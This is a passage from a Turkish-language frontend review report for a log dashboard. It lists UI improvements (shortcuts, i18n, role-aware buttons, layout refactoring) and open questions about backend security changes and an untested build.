7. **Klavye kısayolları** (`/` ile arama, `g l` ile Logs, Esc ile drawer'ı kapatma) ve erişilebilirlik düzeltmeleri (E-22).
8. **i18n (TR/EN)** ve UTC/yerel saat tercihi (E-23).
9. **Rol farkındalığı**: viewer kullanıcılarda admin butonlarını devre dışı bırakmak yerine gizlemek ya da açıklayıcı tooltip göstermek.
10. **Kod yapısı**: tekrar eden topbar ve logout bloklarının (her sayfada kopyalanmış) `AppLayout`'a taşınması; inline stillerin CSS sınıflarına taşınması (CSP ve tema bakımı için de faydalı).

---

## Açık Sorular / Kapsam Dışı Notlar
- E-04 (ip-api HTTP), E-06 (sunucu toplulaştırması), E-11 (SSE'de oturum doğrulama), E-12 (severity), E-13 (CSRF tasarımı) ve E-17'nin bir kısmı **backend değişikliği** gerektiriyor; backend ekibiyle planlanmalı.
- `npm install` ve build çalıştırılmadı (lock dosyası yok, ağ gereksinimi var). CSP'nin globe.gl ile birlikte worker/blob gerektirip gerektirmediği build sonrası tarayıcıda Report-Only modunda doğrulanmalı.
- Vendor kütüphanelerin güncel upstream sürümleri ağ erişimi olmadan doğrulanamadı. Sürümler dosya başlıklarından okundu.
